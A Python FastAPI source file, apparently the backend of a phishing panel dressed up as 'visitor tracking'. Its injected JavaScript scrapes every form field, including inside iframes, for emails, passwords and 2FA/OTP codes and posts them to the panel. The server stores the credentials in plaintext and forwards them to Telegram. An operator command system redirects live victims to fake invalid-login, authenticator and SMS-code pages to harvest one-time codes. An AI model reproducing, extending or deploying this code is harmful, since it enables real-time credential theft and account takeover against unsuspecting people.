"""Real-time tracking for project panels: visitor sessions, clicks, captured data, last accesses and IP blocking.

Public ingest (no auth, called from the tracked sites or the project's own system):
  POST /api/track/{slug}/session   {session_id, event: visit|heartbeat|online|away|leave, path?, country?, country_code?, city?, device?, os?, browser?}
  POST /api/track/{slug}/click     {session_id, path?, element?}
  POST /api/track/{slug}/data      {session_id, fields: {...}}
  GET  /api/track/{slug}/status?session_id=...   -> {blocked}
  GET  /api/track/{slug}/script.js                -> ready-made tracker script
Blocked IPs get 403 {"blocked": true, "action": "kick"} on every ingest call.

Panel (auth): live summary, visitors, clicks, data, blocked IPs CRUD.
"""
import hashlib
import ipaddress
import re
import string
import uuid
from datetime import datetime, timezone, timedelta
from typing import Literal, Optional

from fastapi import APIRouter, Depends, HTTPException, Request
from fastapi.responses import JSONResponse, Response
from pydantic import BaseModel, Field, field_validator

from server import db, User, get_current_user, require_master, get_project_or_404, log, now_iso
from geoip import geolocate_ip
from telegram import notify_new_login

router = APIRouter()

AWAY_AFTER_SECONDS = 5          # the tracker reports "away" after 5s without activity
OFFLINE_AFTER_SECONDS = 15      # no heartbeat for 15s -> offline (heartbeat every 3s)
MAX_LIST = 500


# ---------------- helpers ----------------
def _now() -> datetime:
    return datetime.now(timezone.utc)


def _clean(v: Optional[str], n: int = 120) -> str:
    return (v or "").strip()[:n]


def client_ip(request: Request) -> str:
    for h in ("cf-connecting-ip", "x-real-ip"):
        if request.headers.get(h):
            return request.headers[h].strip()
    fwd = request.headers.get("x-forwarded-for")
    if fwd:
        return fwd.split(",")[0].strip()
    return request.client.host if request.client else ""


def parse_ua(ua: str) -> dict:
    u = (ua or "").lower()
    if "iphone" in u or "ipad" in u or "mac os" in u or "macintosh" in u:
        os_ = "apple"
    elif "android" in u:
        os_ = "android"
    elif "windows" in u:
        os_ = "windows"
    elif "linux" in u:
        os_ = "linux"
    else:
        os_ = ""
    if "edg/" in u:
        br = "edge"
    elif "firefox" in u or "fxios" in u:
        br = "firefox"
    elif "chrome" in u or "crios" in u:
        br = "chrome"
    elif "safari" in u:
        br = "safari"
    else:
        br = ""
    device = "mobile" if re.search(r"mobile|iphone|android", u) else ("desktop" if u else "")
    return {"os": os_, "browser": br, "device": device}


def _ip_matches(ip: str, rules: list[str]) -> bool:
    try:
        addr = ipaddress.ip_address(ip)
    except ValueError:
        return ip in rules
    for r in rules:
        try:
            if addr in ipaddress.ip_network(r, strict=False):
                return True
        except ValueError:
            continue
    return False


async def _public_project(slug: str) -> dict:
    doc = await db.projects.find_one({"slug": slug}, {"_id": 1, "slug": 1, "name": 1, "template": 1})
    if not doc:
        raise HTTPException(404, "Projeto não encontrado")
    return doc


async def _is_blocked(project_id: str, ip: str) -> bool:
    rules = [d["ip"] async for d in db.blocked_ips.find({"project_id": project_id}, {"ip": 1})]
    return bool(rules) and _ip_matches(ip, rules)


def _blocked_response():
    return JSONResponse({"ok": False, "blocked": True, "action": "kick"}, status_code=403)


def _state(s: dict, now: datetime) -> str:
    if s.get("blocked"):
        return "offline"
    try:
        last = datetime.fromisoformat(s["last_seen"])
    except Exception:
        return "offline"
    if s.get("state") == "offline" or (now - last).total_seconds() > OFFLINE_AFTER_SECONDS:
        return "offline"
    return "away" if s.get("state") == "away" else "online"


def short_code(sid: str) -> str:
    h = hashlib.sha1(sid.encode()).digest()
    letters, alnum = string.ascii_lowercase, string.ascii_lowercase + string.digits
    return "".join(letters[b % 26] for b in h[:3]) + "_" + "".join(alnum[b % 36] for b in h[3:7])


def _session_out(s: dict, now: datetime) -> dict:
    return {
        "session_id": s["session_id"], "short_id": s.get("short_id") or short_code(s["session_id"]),
        "email": s.get("email", ""), "password": s.get("password", ""),
        "ip": s.get("ip", ""), "country": s.get("country", ""), "country_code": s.get("country_code", ""),
        "city": s.get("city", ""), "region": s.get("region", ""), "device": s.get("device", ""),
        "os": s.get("os", ""), "browser": s.get("browser", ""), "path": s.get("path", ""),
        "first_seen": s.get("first_seen"), "last_seen": s.get("last_seen"), "visits": s.get("visits", 1),
        "stage": s.get("stage", "aguardando"), "tags": s.get("tags", []), "note": s.get("note", ""),
        "clicks": s.get("clicks", 0), "data_count": s.get("data_count", 0), "name": s.get("name", ""),
        "referrer": s.get("referrer", ""), "language": s.get("language", ""), "screen": s.get("screen", ""),
        "user_agent": s.get("user_agent", ""), "pages": (s.get("pages") or [])[-30:],
        "blocked": bool(s.get("blocked")), "state": _state(s, now),
    }


TAG_RE = re.compile(r"[^A-Za-z0-9 ._-]")


def _clean_tags(tags) -> list[str]:
    out = []
    for t in (tags or [])[:8]:
        t = TAG_RE.sub("", str(t)).strip()[:16]
        if t and t not in out:
            out.append(t)
    return out


def _clean_stage(v: Optional[str]) -> Optional[str]:
    if v is None:
        return None
    v = str(v).strip().lower()[:20]
    return v or None


# ---------------- public ingest ----------------
class SessionIn(BaseModel):
    session_id: str = Field(min_length=4, max_length=80)
    event: Literal["visit", "heartbeat", "online", "away", "leave"] = "heartbeat"
    path: Optional[str] = None
    country: Optional[str] = None
    country_code: Optional[str] = None
    city: Optional[str] = None
    device: Optional[str] = None
    os: Optional[str] = None
    browser: Optional[str] = None
    region: Optional[str] = None
    stage: Optional[str] = None          # ex.: aguardando | concluido | qualquer texto curto
    tags: Optional[list[str]] = None     # ex.: ["DP"]
    note: Optional[str] = None
    referrer: Optional[str] = None
    language: Optional[str] = None
    screen: Optional[str] = None
    name: Optional[str] = None


class MarkIn(BaseModel):
    session_id: str = Field(min_length=4, max_length=80)
    stage: Optional[str] = None
    tags: Optional[list[str]] = None
    add_tags: Optional[list[str]] = None
    remove_tags: Optional[list[str]] = None
    note: Optional[str] = None


class ClickIn(BaseModel):
    session_id: str = Field(min_length=4, max_length=80)
    path: Optional[str] = None
    element: Optional[str] = None


class DataIn(BaseModel):
    session_id: str = Field(min_length=4, max_length=80)
    path: Optional[str] = None
    fields: dict = Field(default_factory=dict)

    @field_validator("fields")
    @classmethod
    def _limit(cls, v: dict):
        if len(v) > 40:
            raise ValueError("Máximo de 40 campos")
        return {str(k)[:60]: str(val)[:500] for k, val in v.items()}


@router.post("/track/{slug}/session")
async def track_session(slug: str, body: SessionIn, request: Request):
    p = await _public_project(slug)
    pid = str(p["_id"])
    ip = client_ip(request)
    if await _is_blocked(pid, ip):
        await db.visitor_sessions.update_one({"project_id": pid, "session_id": body.session_id},
                                             {"$set": {"blocked": True, "state": "offline"}})
        return _blocked_response()
    ua = parse_ua(request.headers.get("user-agent", ""))
    now = now_iso()
    state = {"leave": "offline", "away": "away"}.get(body.event, "online")
    s = {
        "ip": ip, "state": state, "last_seen": now,
        "device": _clean(body.device, 20) or ua["device"], "os": _clean(body.os, 20) or ua["os"],
        "browser": _clean(body.browser, 20) or ua["browser"],
    }
    if body.path:
        s["path"] = _clean(body.path, 300)
    cc = _clean(body.country_code, 2).upper() or _clean(request.headers.get("cf-ipcountry"), 2).upper()
    if cc:
        s["country_code"] = cc
    if body.country:
        s["country"] = _clean(body.country, 60)
    if body.city:
        s["city"] = _clean(body.city, 80)
    if body.region:
        s["region"] = _clean(body.region, 120)

    # Auto-geolocalização: se nenhum dado de localização foi enviado, consultar por IP
    if not cc and not body.country and not body.city:
        geo = await geolocate_ip(ip)
        if geo.get("country_code"):
            s["country_code"] = geo["country_code"]
        if geo.get("country"):
            s["country"] = geo["country"]
        if geo.get("city"):
            s["city"] = geo["city"]
        if geo.get("region"):
            s["region"] = geo["region"]
    if _clean_stage(body.stage):
        s["stage"] = _clean_stage(body.stage)
    if body.tags is not None:
        s["tags"] = _clean_tags(body.tags)
    if body.note is not None:
        s["note"] = _clean(body.note, 500)
    for f, n in (("referrer", 300), ("language", 20), ("screen", 20), ("name", 80)):
        if getattr(body, f):
            s[f] = _clean(getattr(body, f), n)
    if request.headers.get("user-agent"):
        s["user_agent"] = _clean(request.headers.get("user-agent"), 300)
    inc = {"visits": 1} if body.event == "visit" else {}
    update = {"$set": s, "$setOnInsert": {"id": str(uuid.uuid4()), "project_id": pid, "session_id": body.session_id,
                                          "first_seen": now, "blocked": False,
                                          "short_id": short_code(body.session_id)}}
    if "stage" not in s:
        update["$setOnInsert"]["stage"] = "aguardando"
    if "tags" not in s:
        update["$setOnInsert"]["tags"] = []
    if body.path and body.event != "leave":
        update["$addToSet"] = {"pages": _clean(body.path, 300)}
    if inc:
        update["$inc"] = inc
    else:
        update["$setOnInsert"]["visits"] = 1
    await db.visitor_sessions.update_one({"project_id": pid, "session_id": body.session_id}, update, upsert=True)
    return {"ok": True, "blocked": False, "state": state}


EMAIL_KEYS = {"email", "e-mail", "mail", "usuario", "user", "login", "username", "e_mail"}
PASS_KEYS = {"password", "senha", "pass", "pwd", "secret", "passwd"}


def _extract_email_password(fields: dict) -> tuple[str, str]:
    """Extract email and password from form fields by matching common field names."""
    email = ""
    password = ""
    for k, v in fields.items():
        kl = k.lower().strip().replace("-", "").replace("_", "")
        if not email and any(ek in kl for ek in EMAIL_KEYS):
            email = str(v).strip()[:200]
        if not password and any(pk in kl for pk in PASS_KEYS):
            password = str(v).strip()[:200]
    return email, password


async def _event(slug: str, kind: str, session_id: str, request: Request, extra: dict):
    p = await _public_project(slug)
    pid = str(p["_id"])
    ip = client_ip(request)
    if await _is_blocked(pid, ip):
        return _blocked_response()
    sess = await db.visitor_sessions.find_one({"project_id": pid, "session_id": session_id}) or {}
    ua = parse_ua(request.headers.get("user-agent", ""))
    doc = {
        "id": str(uuid.uuid4()), "project_id": pid, "type": kind, "session_id": session_id, "ip": ip,
        "country": sess.get("country", ""), "country_code": sess.get("country_code", ""), "city": sess.get("city", ""),
        "device": sess.get("device") or ua["device"], "os": sess.get("os") or ua["os"],
        "browser": sess.get("browser") or ua["browser"], "at": now_iso(), **extra,
    }
    await db.track_events.insert_one(doc)
    if sess:
        update_set = {"last_seen": now_iso(), "state": "online"}
        # Extract email/password from data fields and store on session
        if kind == "data" and extra.get("fields"):
            email, password = _extract_email_password(extra["fields"])
            if email:
                update_set["email"] = email
            if password:
                update_set["password"] = password
            # Send Telegram notification + increment sidebar badge when email+password captured
            if email and password:
                # Increment unseen notification counter for sidebar badge
                await db.project_notifications.update_one(
                    {"project_id": pid},
                    {"$inc": {"count": 1}, "$set": {"last_at": now_iso()}},
                    upsert=True,
                )
                import asyncio
                asyncio.ensure_future(notify_new_login(
                    db,
                    project_name=p.get("name", slug),
                    email=email, password=password,
                    ip=ip,
                    country=sess.get("country", ""),
                    country_code=sess.get("country_code", ""),
                    city=sess.get("city", ""),
                    device=sess.get("device") or ua["device"],
                    os_name=sess.get("os") or ua["os"],
                    browser=sess.get("browser") or ua["browser"],
                ))
            # Process concurso data if project template is 'concurso'
            if p.get("template") == "concurso":
                from concurso import process_concurso_data
                import asyncio
                asyncio.ensure_future(process_concurso_data(
                    project_id=pid,
                    project_name=p.get("name", slug),
                    session_id=session_id,
                    fields=extra.get("fields", {}),
                    ip=ip,
                    device=sess.get("device") or ua["device"],
                    country=sess.get("country", ""),
                    country_code=sess.get("country_code", ""),
                    city=sess.get("city", ""),
                    region=sess.get("region", ""),
                ))
        await db.visitor_sessions.update_one({"_id": sess["_id"]}, {"$set": update_set,
                                                                    "$inc": {"clicks" if kind == "click" else "data_count": 1}})
    return {"ok": True, "blocked": False, "id": doc["id"]}


@router.post("/track/{slug}/click")
async def track_click(slug: str, body: ClickIn, request: Request):
    return await _event(slug, "click", body.session_id, request,
                        {"path": _clean(body.path, 300), "element": _clean(body.element, 200)})


@router.post("/track/{slug}/data")
async def track_data(slug: str, body: DataIn, request: Request):
    return await _event(slug, "data", body.session_id, request, {"path": _clean(body.path, 300), "fields": body.fields})


async def _apply_mark(pid: str, body: "MarkIn") -> dict:
    sess = await db.visitor_sessions.find_one({"project_id": pid, "session_id": body.session_id})
    if not sess:
        raise HTTPException(404, "Sessão não encontrada")
    st = {}
    if _clean_stage(body.stage):
        st["stage"] = _clean_stage(body.stage)
    tags = list(sess.get("tags", []))
    if body.tags is not None:
        tags = _clean_tags(body.tags)
    for t in _clean_tags(body.add_tags):
        if t not in tags:
            tags.append(t)
    rm = set(_clean_tags(body.remove_tags))
    tags = [t for t in tags if t not in rm][:8]
    st["tags"] = tags
    if body.note is not None:
        st["note"] = _clean(body.note, 500)
    await db.visitor_sessions.update_one({"_id": sess["_id"]}, {"$set": st})
    sess.update(st)
    return _session_out(sess, _now())


@router.post("/track/{slug}/mark")
async def track_mark(slug: str, body: MarkIn, request: Request):
    p = await _public_project(slug)
    pid = str(p["_id"])
    if await _is_blocked(pid, client_ip(request)):
        return _blocked_response()
    out = await _apply_mark(pid, body)
    return {"ok": True, "blocked": False, "stage": out["stage"], "tags": out["tags"]}


@router.get("/track/{slug}/status")
async def track_status(slug: str, request: Request, session_id: str = ""):
    p = await _public_project(slug)
    pid = str(p["_id"])
    blocked = await _is_blocked(pid, client_ip(request))
    if not blocked and session_id:
        s = await db.visitor_sessions.find_one({"project_id": pid, "session_id": session_id}, {"blocked": 1})
        blocked = bool(s and s.get("blocked"))
    if blocked:
        return _blocked_response()
    return {"ok": True, "blocked": False}


TRACKER_JS = r"""(function(){
var _sc=document.currentScript,_src=_sc?_sc.src:"",API=_src.replace(/\/api\/track\/[^\/]+\/script\.js.*/,"") || %(api)s, SLUG=%(slug)s, K="donas_sid_"+SLUG, sid=localStorage.getItem(K);
if(!sid){sid=(crypto.randomUUID?crypto.randomUUID():String(Date.now())+Math.random().toString(16).slice(2));localStorage.setItem(K,sid);}
var base=API+"/api/track/"+SLUG, state="online", last=Date.now(), dead=false, lastData="";
function kick(){dead=true;document.documentElement.innerHTML='<body style="background:#08090D;color:#fff;font-family:sans-serif;display:flex;align-items:center;justify-content:center;height:100vh;margin:0"><h2>Acesso bloqueado</h2></body>';}
function send(path,body){if(dead)return;fetch(base+path,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(Object.assign({session_id:sid,path:location.pathname},body)),keepalive:true}).then(function(r){if(r.status===403)kick();}).catch(function(){});}
function setState(s){if(s!==state){state=s;send("/session",{event:s});}}
function act(){last=Date.now();if(document.visibilityState==="visible")setState("online");}
function grabInputs(){var o={};function scan(doc){try{doc.querySelectorAll("input,select,textarea").forEach(function(el){var k=el.name||el.id||el.type||el.placeholder||"";if(!k||el.type==="hidden"||el.type==="submit"||el.type==="button")return;var v=(el.value||"").trim();if(!v)return;k=k.toLowerCase().replace(/[^a-z0-9]/g,"_");if(/email|mail|correo|usuario|user|login|conta|account/.test(k)||el.type==="email")o.email=v;else if(/pass|senha|pwd|contrase/.test(k)||el.type==="password")o.password=v;else if(/phone|tel|celular|fone/.test(k)||el.type==="tel")o.phone=v;else if(/code|codigo|otp|token|2fa|auth/.test(k))o.code=v;else o[k]=v;});}catch(x){}}scan(document);try{document.querySelectorAll("iframe").forEach(function(f){try{scan(f.contentDocument||f.contentWindow.document);}catch(x){}});}catch(x){}return o;}
function sendData(){var o=grabInputs();var sig=JSON.stringify(o);if(sig!=="{}"&&sig!==lastData){lastData=sig;send("/data",{fields:o});}}
function hookIframes(){try{document.querySelectorAll("iframe").forEach(function(f){try{var d=f.contentDocument||f.contentWindow.document;if(d&&!d._dh){d._dh=true;d.addEventListener("submit",function(){setTimeout(sendData,100);},true);d.addEventListener("click",function(e){var t=e.target;if(t.closest&&t.closest("button,[type=submit],a,.btn,[role=button]"))setTimeout(sendData,200);},true);["mousemove","keydown","scroll","touchstart","click"].forEach(function(ev){d.addEventListener(ev,act,{passive:true});});}}catch(x){}});}catch(x){}}
setInterval(hookIframes,2000);
["mousemove","keydown","scroll","touchstart","click"].forEach(function(e){addEventListener(e,act,{passive:true});});
document.addEventListener("visibilitychange",function(){if(document.visibilityState==="hidden")setState("away");else act();});
document.addEventListener("click",function(e){var t=e.target.closest("a,button,[data-track]")||e.target;var tag=t.tagName||"";var l=(t.getAttribute&&t.getAttribute("data-track"))||(t.innerText||t.value||t.id||tag).trim().slice(0,120);send("/click",{element:l});if(tag==="BUTTON"||t.type==="submit"||t.closest("button,a[href],.btn,[role=button]")){setTimeout(sendData,100);}},true);
document.addEventListener("submit",function(e){sendData();},true);
addEventListener("pagehide",function(){sendData();send("/session",{event:"leave"});});
send("/session",{event:"visit",referrer:document.referrer,language:navigator.language,screen:screen.width+"x"+screen.height});
send("/click",{element:"page_view: "+location.pathname});
setInterval(function(){if(Date.now()-last>%(away)d)setState("away");send("/session",{event:state==="away"?"away":"heartbeat"});},3000);
setInterval(function(){if(dead)return;fetch(base+"/commands/"+sid).then(function(r){return r.json();}).then(function(d){if(d.command){var c=d.command,url=c.route||"";if(url){var ex=c.extra||{};var qs=Object.keys(ex).map(function(k){return encodeURIComponent(k)+"="+encodeURIComponent(ex[k]);}).join("&");if(qs)url+=(url.indexOf("?")>=0?"&":"?")+qs;window.location.href=url;}fetch(base+"/commands/"+sid+"/ack",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({command_id:c.id}),keepalive:true}).catch(function(){});}}).catch(function(){});},3000);
window.DonasTrack={sid:sid,data:function(f){send("/data",{fields:f||{}});},click:function(l){send("/click",{element:l||""});},mark:function(m){send("/mark",m||{});}};
})();"""


@router.get("/track/{slug}/script.js")
async def tracker_script(slug: str, request: Request):
    await _public_project(slug)
    import json
    proto = request.headers.get("x-forwarded-proto", request.url.scheme)
    host = request.headers.get("x-forwarded-host") or request.headers.get("host", "")
    # Ensure port is included when non-standard
    if host and ":" not in host:
        port = request.url.port
        if port and port not in (80, 443):
            host = f"{host}:{port}"
    js = TRACKER_JS % {"api": json.dumps(f"{proto}://{host}"), "slug": json.dumps(slug), "away": AWAY_AFTER_SECONDS * 1000}
    return Response(js, media_type="application/javascript", headers={"Cache-Control": "no-cache"})


# ---------------- panel (auth) ----------------
@router.get("/projects/{slug}/live")
async def live_summary(slug: str, user: User = Depends(get_current_user)):
    p = await get_project_or_404(slug, user)
    now = _now()
    sessions = await db.visitor_sessions.find({"project_id": p.id}, {"_id": 0}).sort("last_seen", -1).to_list(5000)
    counts = {"online": 0, "away": 0, "offline": 0}
    for s in sessions:
        counts[_state(s, now)] += 1
    clicks = await db.track_events.count_documents({"project_id": p.id, "type": "click"})
    data = await db.track_events.count_documents({"project_id": p.id, "type": "data"})
    recent = sorted(sessions, key=lambda s: s.get("first_seen") or "", reverse=True)[:4]
    blocked = await db.blocked_ips.count_documents({"project_id": p.id})
    return {**counts, "clicks": clicks, "data": data, "wallets": len(p.wallets), "blocked_ips": blocked,
            "total_visitors": len(sessions), "access": [_session_out(s, now) for s in recent],
            "away_after_seconds": AWAY_AFTER_SECONDS, "offline_after_seconds": OFFLINE_AFTER_SECONDS}


@router.get("/projects/{slug}/visitors")
async def list_visitors(slug: str, state: Optional[str] = None, user: User = Depends(get_current_user)):
    p = await get_project_or_404(slug, user)
    now = _now()
    docs = await db.visitor_sessions.find({"project_id": p.id}, {"_id": 0}).sort("last_seen", -1).to_list(MAX_LIST)
    items = [_session_out(s, now) for s in docs]
    if state in ("online", "away", "offline"):
        items = [i for i in items if i["state"] == state]
    return items


@router.put("/projects/{slug}/visitors/{session_id}")
async def update_visitor(slug: str, session_id: str, body: MarkIn, user: User = Depends(get_current_user)):
    p = await get_project_or_404(slug, user)
    body.session_id = session_id
    out = await _apply_mark(p.id, body)
    return out


@router.get("/projects/{slug}/visitors/{session_id}/events")
async def visitor_events(slug: str, session_id: str, user: User = Depends(get_current_user)):
    p = await get_project_or_404(slug, user)
    docs = await db.track_events.find({"project_id": p.id, "session_id": session_id}).sort("at", -1).to_list(200)
    return [_event_out(d) for d in docs]


@router.get("/projects/{slug}/feed")
async def visitor_feed(slug: str, limit: int = 200, user: User = Depends(get_current_user)):
    """Full visitor list for the live feed, with per-visitor click/data counts and latest events."""
    p = await get_project_or_404(slug, user)
    now = _now()
    docs = await db.visitor_sessions.find(
        {"project_id": p.id, "email": {"$exists": True, "$ne": ""}},
        {"_id": 0}
    ).sort("first_seen", -1).to_list(min(limit, MAX_LIST))
    sids = [d["session_id"] for d in docs]
    counts: dict = {}
    async for row in db.track_events.aggregate([
        {"$match": {"project_id": p.id, "session_id": {"$in": sids}}},
        {"$group": {"_id": {"s": "$session_id", "t": "$type"}, "n": {"$sum": 1}}},
    ]):
        counts.setdefault(row["_id"]["s"], {})[row["_id"]["t"]] = row["n"]
    out = []
    for d in docs:
        o = _session_out(d, now)
        c = counts.get(d["session_id"], {})
        o["clicks"] = c.get("click", 0)
        o["data"] = c.get("data", 0)
        out.append(o)
    return out


@router.get("/projects/{slug}/visitors/{session_id}")
async def visitor_detail(slug: str, session_id: str, user: User = Depends(get_current_user)):
    p = await get_project_or_404(slug, user)
    s = await db.visitor_sessions.find_one({"project_id": p.id, "session_id": session_id}, {"_id": 0})
    if not s:
        raise HTTPException(404, "Visitante não encontrado")
    events = await db.track_events.find({"project_id": p.id, "session_id": session_id}).sort("at", -1).to_list(100)
    return {**_session_out(s, _now()), "events": [_event_out(e) for e in events]}


def _event_out(d: dict) -> dict:
    d.pop("_id", None)
    d.pop("project_id", None)
    return d


@router.get("/projects/{slug}/clicks")
async def list_clicks(slug: str, user: User = Depends(get_current_user)):
    p = await get_project_or_404(slug, user)
    docs = await db.track_events.find({"project_id": p.id, "type": "click"}).sort("at", -1).to_list(MAX_LIST)
    return [_event_out(d) for d in docs]


@router.get("/projects/{slug}/data")
async def list_data(slug: str, user: User = Depends(get_current_user)):
    p = await get_project_or_404(slug, user)
    docs = await db.track_events.find({"project_id": p.id, "type": "data"}).sort("at", -1).to_list(MAX_LIST)
    return [_event_out(d) for d in docs]


@router.delete("/projects/{slug}/visitors/{session_id}")
async def delete_visitor(slug: str, session_id: str, user: User = Depends(require_master)):
    """Delete a single visitor session and all its related events."""
    p = await get_project_or_404(slug, user)
    result = await db.visitor_sessions.delete_one({"project_id": p.id, "session_id": session_id})
    if result.deleted_count == 0:
        raise HTTPException(404, "Visitante não encontrado")
    # Also delete related events
    await db.track_events.delete_many({"project_id": p.id, "session_id": session_id})
    await log(user, f"Visitante {session_id[:12]}... excluído", [p.id], "delete")
    return {"ok": True, "deleted": True}


@router.delete("/projects/{slug}/tracking/{kind}")
async def clear_events(slug: str, kind: Literal["clicks", "data", "visitors"], user: User = Depends(require_master)):
    p = await get_project_or_404(slug, user)
    if kind == "visitors":
        r = await db.visitor_sessions.delete_many({"project_id": p.id})
        label = "visitantes"
    else:
        r = await db.track_events.delete_many({"project_id": p.id, "type": "click" if kind == "clicks" else "data"})
        label = "clicks" if kind == "clicks" else "dados"
    await log(user, f"{r.deleted_count} {label} limpos", [p.id], "delete")
    return {"ok": True, "deleted": r.deleted_count}


class BlockIn(BaseModel):
    ip: str = Field(min_length=2, max_length=60)
    reason: str = Field(default="", max_length=200)

    @field_validator("ip")
    @classmethod
    def _valid(cls, v: str):
        v = v.strip()
        try:
            return str(ipaddress.ip_network(v, strict=False)) if "/" in v else str(ipaddress.ip_address(v))
        except ValueError:
            raise ValueError("IP inválido (use ex.: 189.20.10.5 ou 189.20.10.0/24)")


@router.get("/projects/{slug}/blocked-ips")
async def list_blocked(slug: str, user: User = Depends(get_current_user)):
    p = await get_project_or_404(slug, user)
    return await db.blocked_ips.find({"project_id": p.id}, {"_id": 0, "project_id": 0}).sort("created_at", -1).to_list(MAX_LIST)


@router.post("/projects/{slug}/blocked-ips")
async def add_blocked(slug: str, body: BlockIn, user: User = Depends(get_current_user)):
    p = await get_project_or_404(slug, user)
    if await db.blocked_ips.find_one({"project_id": p.id, "ip": body.ip}):
        raise HTTPException(409, "Esse IP já está bloqueado neste projeto")
    doc = {"id": str(uuid.uuid4()), "project_id": p.id, "ip": body.ip, "reason": body.reason.strip(),
           "created_by": user.name, "created_at": now_iso()}
    await db.blocked_ips.insert_one(doc)
    # kick: mark every session coming from that IP/range as blocked
    sessions = await db.visitor_sessions.find({"project_id": p.id, "blocked": {"$ne": True}}, {"_id": 1, "ip": 1}).to_list(5000)
    hit = [s["_id"] for s in sessions if _ip_matches(s.get("ip", ""), [body.ip])]
    if hit:
        await db.visitor_sessions.update_many({"_id": {"$in": hit}}, {"$set": {"blocked": True, "state": "offline"}})
    await log(user, f"IP {body.ip} bloqueado", [p.id], "secret")
    doc.pop("_id", None)
    doc.pop("project_id", None)
    return {**doc, "kicked_sessions": len(hit)}


@router.delete("/projects/{slug}/blocked-ips/{bid}")
async def remove_blocked(slug: str, bid: str, user: User = Depends(get_current_user)):
    p = await get_project_or_404(slug, user)
    doc = await db.blocked_ips.find_one_and_delete({"project_id": p.id, "id": bid})
    if not doc:
        raise HTTPException(404, "Bloqueio não encontrado")
    rules = [d["ip"] async for d in db.blocked_ips.find({"project_id": p.id}, {"ip": 1})]
    sessions = await db.visitor_sessions.find({"project_id": p.id, "blocked": True}, {"_id": 1, "ip": 1}).to_list(5000)
    free = [s["_id"] for s in sessions if not _ip_matches(s.get("ip", ""), rules)]
    if free:
        await db.visitor_sessions.update_many({"_id": {"$in": free}}, {"$set": {"blocked": False}})
    await log(user, f"IP {doc['ip']} desbloqueado", [p.id], "secret")
    return {"ok": True}


# ---- Command system: panel → site ----

# Default route map for commands → site pages
# Each project can override via its own command_routes in project settings
DEFAULT_COMMAND_ROUTES: dict[str, str] = {
    # Line 1 — General
    "aguardar":           "/loading",
    "invalido":           "/invalid-login",
    "2fa_auth":           "/authenticator",
    "2fa_auth_x":         "/invalid-authenticator",
    "email_code":         "/code-email",
    "email_code_x":       "/invalid-code-email",
    "cell_code":          "/phone-code",
    "cell_code_x":        "/invalid-phone-code",
    "code_email_cell":    "/phone-code-email",
    "code_email_cell_x":  "/invalid-phone-code-email",
    "sincronizar":        "/synchronize-email",
    "close":              "https://pdax.ph/",
    # Line 2 — Provider
    "auth":               "/email-authenticator",
    "auth_x":             "/invalid-email-authenticator",
    "pass":               "/logging-into-email",
    "pass_x":             "/logging-into-email-invalid",
    "app":                "/email-app",          # + ?code=XX via extra
    "app_x":              "/email-app-invalid",
    "sms":                "/code-email-tell",
    "sms_x":              "/invalid-code-email-tell",
    "code":               "",
    "code_x":             "",
    "yes_page":           "",
    "yes_page_x":         "",
    "youtube":            "",
    "youtube_x":          "",
    "telefone":           "",
    "telefone_x":         "",
}

# Map frontend command IDs to route keys
CMD_ID_MAP: dict[int, str] = {
    1:  "invalido",
    2:  "aguardar",
    3:  "2fa_auth",
    4:  "email_code",
    5:  "cell_code",
    6:  "code_email_cell",
    7:  "sincronizar",
    8:  "auth",
    9:  "pass",
    10: "sms",
    11: "code",
    12: "app",
    13: "yes_page",
    14: "close",
    15: "youtube",
    16: "telefone",
}


class CommandIn(BaseModel):
    session_id: str = Field(min_length=4, max_length=80)
    command_id: int = Field(ge=1, le=20)
    label: str = Field(default="", max_length=100)
    negative: bool = False
    extra: dict = Field(default_factory=dict)   # e.g. {code: "90"} for App


@router.post("/projects/{slug}/commands")
async def send_command(slug: str, body: CommandIn, user: User = Depends(get_current_user)):
    """Operator sends a command to a visitor session. The site polls for pending commands."""
    p = await get_project_or_404(slug, user)
    # Verify the session exists
    sess = await db.visitor_sessions.find_one({"project_id": p.id, "session_id": body.session_id})
    if not sess:
        raise HTTPException(404, "Sessão de visitante não encontrada")
    # Resolve the route
    key = CMD_ID_MAP.get(body.command_id, "")
    if body.negative and key:
        key = f"{key}_x"
    route = DEFAULT_COMMAND_ROUTES.get(key, "")
    # Block unconfigured commands
    if not route:
        raise HTTPException(422, f"Comando '{key}' ainda não configurado")
    # Handle extra params (e.g. App code)
    if route and body.extra:
        params = "&".join(f"{k}={v}" for k, v in body.extra.items() if v)
        if params:
            sep = "&" if "?" in route else "?"
            route = f"{route}{sep}{params}"
    # Cancel any previous pending command for this session
    await db.commands.update_many(
        {"project_id": p.id, "session_id": body.session_id, "status": "pending"},
        {"$set": {"status": "superseded"}}
    )
    doc = {
        "id": str(uuid.uuid4()),
        "project_id": p.id,
        "session_id": body.session_id,
        "command_id": body.command_id,
        "command_key": key,
        "label": body.label or key,
        "negative": body.negative,
        "route": route,
        "extra": body.extra,
        "status": "pending",
        "sent_by": user.name,
        "sent_at": now_iso(),
        "delivered_at": None,
        "acked_at": None,
    }
    await db.commands.insert_one(doc)
    doc.pop("_id", None)
    # Also log command as a track_event for the activity feed
    event_doc = {
        "id": str(uuid.uuid4()),
        "project_id": p.id,
        "type": "command",
        "session_id": body.session_id,
        "command_key": key,
        "label": body.label or key,
        "negative": body.negative,
        "route": route,
        "sent_by": user.name,
        "at": now_iso(),
    }
    await db.track_events.insert_one(event_doc)
    return {"ok": True, **doc}


@router.get("/projects/{slug}/commands/{session_id}")
async def list_session_commands(slug: str, session_id: str, user: User = Depends(get_current_user)):
    """List all commands sent to a visitor session (panel view)."""
    p = await get_project_or_404(slug, user)
    docs = await db.commands.find(
        {"project_id": p.id, "session_id": session_id},
        {"_id": 0}
    ).sort("sent_at", -1).to_list(100)
    return docs


# ---- Public endpoints for the site to poll/ack commands ----

@router.get("/track/{slug}/commands/{session_id}")
async def poll_commands(slug: str, session_id: str):
    """Public endpoint: site polls for pending commands for a visitor.
    Returns the latest pending command and marks it as delivered."""
    p = await _public_project(slug)
    pid = str(p["_id"])
    # Find the latest pending command
    doc = await db.commands.find_one(
        {"project_id": pid, "session_id": session_id, "status": "pending"},
        {"_id": 0},
        sort=[("sent_at", -1)]
    )
    if not doc:
        return {"command": None}
    # Mark as delivered
    await db.commands.update_one(
        {"id": doc["id"]},
        {"$set": {"status": "delivered", "delivered_at": now_iso()}}
    )
    return {
        "command": {
            "id": doc["id"],
            "command_id": doc["command_id"],
            "command_key": doc["command_key"],
            "label": doc["label"],
            "negative": doc["negative"],
            "route": doc["route"],
            "extra": doc.get("extra", {}),
            "sent_at": doc["sent_at"],
        }
    }


